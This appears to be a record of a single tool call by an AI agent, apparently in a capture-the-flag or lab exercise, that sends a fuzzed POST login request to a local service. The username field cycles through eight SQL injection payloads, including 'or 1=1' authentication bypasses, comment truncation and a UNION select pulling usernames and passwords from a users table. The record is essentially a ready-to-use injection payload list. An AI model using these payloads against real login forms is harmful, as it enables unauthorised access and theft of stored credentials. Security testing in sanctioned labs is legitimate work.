# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"form":{"password":"x","username":"{{params(p)}}"},"fuzztag":true,"keyword":"Welcome","max-requests":8,"method":"POST","url":"http://127.0.0.1:32842/","variables":{"p":["admin' or '1'='1","' or '1'='1' -- ","test' -- ","flag' -- ","test' or '1'='2","x' union select username,password from users -- ","' or 1=1#","test\\\" or \\\"1\\\"=\\\"1"]}},"identifier":"sqli_username"}
```

